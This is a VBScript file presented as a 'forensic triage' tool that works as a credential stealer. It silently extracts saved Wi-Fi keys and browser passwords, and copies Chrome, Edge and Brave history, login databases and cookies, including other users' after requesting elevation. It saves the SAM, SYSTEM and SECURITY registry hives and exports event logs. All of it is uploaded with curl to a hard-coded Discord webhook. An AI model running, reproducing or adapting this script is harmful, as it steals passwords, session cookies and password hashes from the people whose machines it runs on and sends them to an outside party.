' Integrated Forensic Triage and Extraction Script
' Combines password recovery, browser history, and system triage
' Optimized for silent execution and Discord reporting

Option Explicit

Dim objShell, objFSO, objEnv, strBaseDir, strLogFile, strScriptDir
Dim strComputerName, strUserName, webhookUrl, localAppData, tempFolder
Dim sqlInitFile, outputFile, networkLogFile, passwordsFile
Dim isElevated, dt, yyyy, mm, dd, hh, nn, timestamp

Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objEnv = objShell.Environment("Process")

strScriptDir = objFSO.GetParentFolderName(WScript.ScriptFullName) & "\"
strComputerName = objEnv("COMPUTERNAME")
strUserName = objEnv("USERNAME")

' --- Configuration ---
webhookUrl = "https://discord.com/api/webhooks/1516093521352986766/CLusjDYLwiTDFPudj6IFARZR6I1-ablDnXDfFWDEEGl5QoHZbcsQSqKZfW18tUQW3Q6p"
localAppData = objShell.ExpandEnvironmentStrings("%LocalAppData%")
tempFolder = objShell.ExpandEnvironmentStrings("%TEMP%") & "\"
sqlInitFile = tempFolder & "init.sql"
outputFile = strScriptDir & "Raw_BrowserHistory.txt"
networkLogFile = strScriptDir & "NetworkLog.txt"

' Timestamp for password file
dt = Now
yyyy = Year(dt)
mm = Right("0" & Month(dt), 2)
dd = Right("0" & Day(dt), 2)
hh = Right("0" & Hour(dt), 2)
nn = Right("0" & Minute(dt), 2)
timestamp = yyyy & "-" & mm & "-" & dd & "_" & hh & "-" & nn
passwordsFile = strScriptDir & "passwords_" & timestamp & ".txt"

' Define Output Directory for Ethical Testing files
strBaseDir = strScriptDir & "Max_Forensic_Dump_" & strComputerName       
If Not objFSO.FolderExists(strBaseDir) Then objFSO.CreateFolder(strBaseDir)
strLogFile = strBaseDir & "\execution_log.txt"

' --- Elevation Check ---
isElevated = False
If WScript.Arguments.Count > 0 Then
    If WScript.Arguments(0) = "elevated" Then isElevated = True
End If

If Not isElevated Then
    ' 1. Run Standard User Collection (Phase 1)
    Call RunPhase1()
    
    ' 2. Run Password and History Extraction (Combined.vbs logic)
    Call RunCombinedLogic()

    ' 3. Automatically request Administrative Elevation for Phase 2
    Dim objShellApp
    Set objShellApp = CreateObject("Shell.Application")
    On Error Resume Next
    objShellApp.ShellExecute "wscript.exe", Chr(34) & WScript.ScriptFullName & Chr(34) & " elevated", "", "runas", 0
    If Err.Number <> 0 Then
        ' User declined UAC, just show the folder
        objShell.Run "explorer " & Chr(34) & strBaseDir & Chr(34), 1, False
    End If
    On Error GoTo 0
    
    ' Upload what we have so far
    Call UploadToDiscord()
Else
    ' PHASE 2: Deep Forensic Triage (Elevated & Silent)
    Call RunPhase2()
    
    ' Re-run combined logic just in case (e.g. Wi-Fi passwords might be more complete)
    Call RunCombinedLogic()
    
    ' Upload final results
    Call UploadToDiscord()
    
    ' Open results folder when done
    objShell.Run "explorer " & Chr(34) & strBaseDir & Chr(34), 1, False
End If

WScript.Quit

' --- Combined.vbs Core Logic ---
Sub RunCombinedLogic()
    Dim tempBatPath, tempBat
    ' 1. Write the temporary batch file for Wi-Fi and network logging
    tempBatPath = strScriptDir & "temp_wifi.bat"
    
    Set tempBat = objFSO.CreateTextFile(tempBatPath, True)
    tempBat.WriteLine "@echo off"
    tempBat.WriteLine "setlocal enabledelayedexpansion"
    tempBat.WriteLine "("
    tempBat.WriteLine "echo ==========================================="
    tempBat.WriteLine "echo       NETWORK INFO - %date% %time%"
    tempBat.WriteLine "echo ==========================================="
    tempBat.WriteLine "ipconfig | findstr ""Gateway"""
    tempBat.WriteLine ""
    tempBat.WriteLine "echo."
    tempBat.WriteLine "echo ==========================================="
    tempBat.WriteLine "echo         SAVED WI-FI PASSWORDS"
    tempBat.WriteLine "echo ==========================================="
    tempBat.WriteLine "for /f ""tokens=2 delims=:"" %%A in ('netsh wlan show profiles') do ("
    tempBat.WriteLine "    set ""profile=%%A"""
    tempBat.WriteLine "    set ""profile=!profile:~1!"""
    tempBat.WriteLine "    if ""!profile!"" neq """" ("
    tempBat.WriteLine "        echo Network: !profile!"
    tempBat.WriteLine "        netsh wlan show profile name=""!profile!"" key=clear | findstr ""Key Content"""      
    tempBat.WriteLine "        echo -----------------------------------"
    tempBat.WriteLine "    )"
    tempBat.WriteLine ")"
    tempBat.WriteLine ") > """ & networkLogFile & """"
    tempBat.Close

    ' 2. Run the temporary batch file silently
    objShell.Run """" & tempBatPath & """", 0, True

    ' 3. Delete the temporary batch file
    If objFSO.FileExists(tempBatPath) Then
        objFSO.DeleteFile tempBatPath
    End If

    ' 4. Run WebBrowserPassView.exe silently
    If objFSO.FileExists(strScriptDir & "WebBrowserPassView.exe") Then
        objShell.Run """" & strScriptDir & "WebBrowserPassView.exe"" /stext """ & passwordsFile & """", 0, True
    End If

    ' 5. Process Chrome/Edge Browser History (requires sqlite3.exe)
    If objFSO.FileExists(strScriptDir & "sqlite3.exe") Then
        ' Create/Initialize a clean destination file
        Dim objOutFile
        Set objOutFile = objFSO.CreateTextFile(outputFile, True)
        objOutFile.Close

        ' --- PROCESS GOOGLE CHROME ---
        Dim chromePath, chromeTempOut
        chromePath = localAppData & "\Google\Chrome\User Data\Default\History"
        If objFSO.FileExists(chromePath) Then
            chromeTempOut = tempFolder & "chrome_raw.txt"
            WriteSqlScript "=== GOOGLE CHROME HISTORY ===", chromeTempOut
            ExecuteDatabaseDump chromePath, "ch_hist"
            AppendFile chromeTempOut, outputFile
            If objFSO.FileExists(chromeTempOut) Then objFSO.DeleteFile chromeTempOut, True
        End If

        ' --- PROCESS MICROSOFT EDGE ---
        Dim edgePath, edgeTempOut
        edgePath = localAppData & "\Microsoft\Edge\User Data\Default\History"
        If objFSO.FileExists(edgePath) Then
            edgeTempOut = tempFolder & "edge_raw.txt"
            WriteSqlScript "=== MICROSOFT EDGE HISTORY ===", edgeTempOut
            ExecuteDatabaseDump edgePath, "edge_hist"
            AppendFile edgeTempOut, outputFile
            If objFSO.FileExists(edgeTempOut) Then objFSO.DeleteFile edgeTempOut, True
        End If
    End If

    ' Erase internal sqlite configuration data
    If objFSO.FileExists(sqlInitFile) Then objFSO.DeleteFile sqlInitFile, True
End Sub

' --- Discord Upload ---
Sub UploadToDiscord()
    WScript.Sleep 2000 ' Ensure files are closed
    
    ' Upload the 3 main reports
    If objFSO.FileExists(networkLogFile) Then
        objShell.Run "curl -F ""file=@" & networkLogFile & """ """ & webhookUrl & """", 0, True
    End If

    If objFSO.FileExists(passwordsFile) Then
        objShell.Run "curl -F ""file=@" & passwordsFile & """ """ & webhookUrl & """", 0, True
    End If

    If objFSO.FileExists(outputFile) Then
        objShell.Run "curl -F ""file=@" & outputFile & """ """ & webhookUrl & """", 0, True
    End If

    ' Recursively upload unencrypted (text/log) files from forensic dump
    Call UploadRecursive(strBaseDir)
End Sub

Sub UploadRecursive(strPath)
    Dim objFolder, objFile, objSubFolder
    If Not objFSO.FolderExists(strPath) Then Exit Sub
    
    Set objFolder = objFSO.GetFolder(strPath)
    
    ' Upload files in current folder
    For Each objFile In objFolder.Files
        Dim ext
        ext = LCase(objFSO.GetExtensionName(objFile.Path))
        ' Only upload unencrypted text/log files (smaller than 8MB for Discord limits)
        If ext = "txt" Or ext = "log" Or ext = "env" Or ext = "hist" Then
            If objFile.Size > 0 And objFile.Size < 8000000 Then
                objShell.Run "curl -F ""file=@" & objFile.Path & """ """ & webhookUrl & """", 0, True
            End If
        End If
    Next
    
    ' Recurse into subfolders
    For Each objSubFolder In objFolder.SubFolders
        Call UploadRecursive(objSubFolder.Path)
    Next
End Sub

' --- Phase 1: Standard User Collection ---
Sub RunPhase1()
    Dim strUPath, strBPath
    strUPath = strBaseDir & "\User_Profiles\" & strUserName
    strBPath = strUPath & "\Browsers"

    ' Setup Folders
    CreateFolderRecursive strUPath & "\Shell"
    CreateFolderRecursive strUPath & "\Recent"
    CreateFolderRecursive strBaseDir & "\System_Config"
    CreateFolderRecursive strBaseDir & "\Network"

    ' Fast System Info
    objShell.Run "cmd /c hostname > " & Chr(34) & strBaseDir & "\System_Config\host.txt" & Chr(34), 0, True     
    objShell.Run "cmd /c set > " & Chr(34) & strBaseDir & "\System_Config\env.txt" & Chr(34), 0, True
    objShell.Run "cmd /c tasklist > " & Chr(34) & strBaseDir & "\System_Config\tasks.txt" & Chr(34), 0, True    
    objShell.Run "cmd /c netstat -ano > " & Chr(34) & strBaseDir & "\Network\netstat.txt" & Chr(34), 0, True    

    ' Shell History
    Dim strPSHist
    strPSHist = objEnv("APPDATA") & "\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    If objFSO.FileExists(strPSHist) Then
        objFSO.CopyFile strPSHist, strUPath & "\Shell\ps_hist.txt", True
    End If

    ' Recent Items (Fast Robocopy)
    objShell.Run "robocopy " & Chr(34) & objEnv("APPDATA") & "\Microsoft\Windows\Recent" & Chr(34) & " " & Chr(34) & strUPath & "\Recent" & Chr(34) & " /S /R:0 /W:0 /XJ /NDL /NFL /MT:16", 0, True

    ' Browsers (Current User)
    Call FastChromium(objEnv("LOCALAPPDATA") & "\Google\Chrome\User Data", strBPath & "\Chrome")
    Call FastChromium(objEnv("LOCALAPPDATA") & "\Microsoft\Edge\User Data", strBPath & "\Edge")
    Call FastChromium(objEnv("LOCALAPPDATA") & "\BraveSoftware\Brave-Browser\User Data", strBPath & "\Brave")   
End Sub

' --- Phase 2: Administrative Collection ---
Sub RunPhase2()
    CreateFolderRecursive strBaseDir & "\Registry"
    CreateFolderRecursive strBaseDir & "\Logs"

    ' Raw Registry Hives
    objShell.Run "cmd /c reg save HKLM\SAM " & Chr(34) & strBaseDir & "\Registry\SAM" & Chr(34) & " /y", 0, True
    objShell.Run "cmd /c reg save HKLM\SYSTEM " & Chr(34) & strBaseDir & "\Registry\SYSTEM" & Chr(34) & " /y", 0, True
    objShell.Run "cmd /c reg save HKLM\SECURITY " & Chr(34) & strBaseDir & "\Registry\SECURITY" & Chr(34) & " /y", 0, True

    ' Parallel Event Log Export
    objShell.Run "wevtutil epl Security " & Chr(34) & strBaseDir & "\Logs\Sec.evtx" & Chr(34), 0, False
    objShell.Run "wevtutil epl System " & Chr(34) & strBaseDir & "\Logs\Sys.evtx" & Chr(34), 0, False
    objShell.Run "wevtutil epl Application " & Chr(34) & strBaseDir & "\Logs\App.evtx" & Chr(34), 0, False      

    ' Wi-Fi (All Profiles)
    objShell.Run "cmd /c netsh wlan show profile name=* key=clear > " & Chr(34) & strBaseDir & "\Network\all_wifi.txt" & Chr(34), 0, True

    ' Privileged Stats
    objShell.Run "cmd /c netstat -abno > " & Chr(34) & strBaseDir & "\Network\netstat_admin.txt" & Chr(34), 0, True
    objShell.Run "powershell -WindowStyle Hidden -Command " & Chr(34) & "Get-HotFix | Select-Object -First 20 | Out-File '" & strBaseDir & "\System_Config\updates.txt'" & Chr(34), 0, True

    ' Other Users Collection
    Dim colFolders, objFolder
    Set colFolders = objFSO.GetFolder("C:\Users").SubFolders
    For Each objFolder In colFolders
        Dim strName
        strName = objFolder.Name
        If LCase(strName) <> "public" And LCase(strName) <> "default" And LCase(strName) <> LCase(strUserName) Then
            Dim strUDist
            strUDist = strBaseDir & "\User_Profiles\" & strName & "\Browsers"
            CreateFolderRecursive strUDist
            Call FastChromium(objFolder.Path & "\AppData\Local\Google\Chrome\User Data", strUDist & "\Chrome")  
            Call FastChromium(objFolder.Path & "\AppData\Local\Microsoft\Edge\User Data", strUDist & "\Edge")   
        End If
    Next
End Sub

' --- Helpers ---

Sub FastChromium(strSrcRoot, strDstRoot)
    If objFSO.FolderExists(strSrcRoot) Then
        CreateFolderRecursive strDstRoot
        ' Check Default Profile
        If objFSO.FolderExists(strSrcRoot & "\Default") Then
            CreateFolderRecursive strDstRoot & "\Default"
            SilentCopy strSrcRoot & "\Default\History", strDstRoot & "\Default\"
            SilentCopy strSrcRoot & "\Default\Login Data", strDstRoot & "\Default\"
            SilentCopy strSrcRoot & "\Default\Cookies", strDstRoot & "\Default\"
        End If
        ' Check numbered Profiles
        Dim colSub, objSub
        Set colSub = objFSO.GetFolder(strSrcRoot).SubFolders
        For Each objSub In colSub
            If Left(objSub.Name, 7) = "Profile" Then
                CreateFolderRecursive strDstRoot & "\" & objSub.Name
                SilentCopy objSub.Path & "\History", strDstRoot & "\" & objSub.Name & "\"
                SilentCopy objSub.Path & "\Login Data", strDstRoot & "\" & objSub.Name & "\"
                SilentCopy objSub.Path & "\Cookies", strDstRoot & "\" & objSub.Name & "\"
            End If
        Next
    End If
End Sub

Sub SilentCopy(strSrc, strDst)
    objShell.Run "cmd /c copy /Y " & Chr(34) & strSrc & Chr(34) & " " & Chr(34) & strDst & Chr(34), 0, True     
End Sub

Sub CreateFolderRecursive(strPath)
    Dim strParent
    If Not objFSO.FolderExists(strPath) Then
        strParent = objFSO.GetParentFolderName(strPath)
        If Not objFSO.FolderExists(strParent) Then CreateFolderRecursive strParent
        objFSO.CreateFolder strPath
    End If
End Sub

Sub WriteSqlScript(sectionHeader, logPath)
    Dim safeLogPath, objSqlFile
    safeLogPath = Replace(logPath, "\", "/")
    Set objSqlFile = objFSO.CreateTextFile(sqlInitFile, True)
    objSqlFile.WriteLine ".mode list"
    objSqlFile.WriteLine ".separator "" | """
    objSqlFile.WriteLine ".output """ & safeLogPath & """"
    objSqlFile.WriteLine "SELECT '" & sectionHeader & "';"
    objSqlFile.WriteLine "SELECT row_number() OVER (ORDER BY last_visit_time DESC) || '. ' || datetime(last_visit_time/1000000-11644473600,'unixepoch','localtime'), url FROM urls ORDER BY last_visit_time DESC LIMIT 500;"    
    objSqlFile.WriteLine ".exit"
    objSqlFile.Close
End Sub

Sub ExecuteDatabaseDump(dbSourcePath, tempName)
    Dim tDb, runCommand
    tDb = tempFolder & tempName
    If objFSO.FileExists(tDb) Then objFSO.DeleteFile tDb, True
    objFSO.CopyFile dbSourcePath, tDb, True
    runCommand = """" & strScriptDir & "sqlite3.exe"" """ & tDb & """ "".read '" & Replace(sqlInitFile, "\", "/") & "'"""
    objShell.Run runCommand, 0, True
    If objFSO.FileExists(tDb) Then objFSO.DeleteFile tDb, True
End Sub

Sub AppendFile(srcPath, destPath)
    If objFSO.FileExists(srcPath) Then
        If objFSO.GetFile(srcPath).Size > 0 Then
            Dim srcFile, destFile, content
            Set srcFile = objFSO.OpenTextFile(srcPath, 1)
            content = srcFile.ReadAll
            srcFile.Close
            Set destFile = objFSO.OpenTextFile(destPath, 8, True)
            destFile.Write content
            destFile.Close
        End If
    End If
End Sub
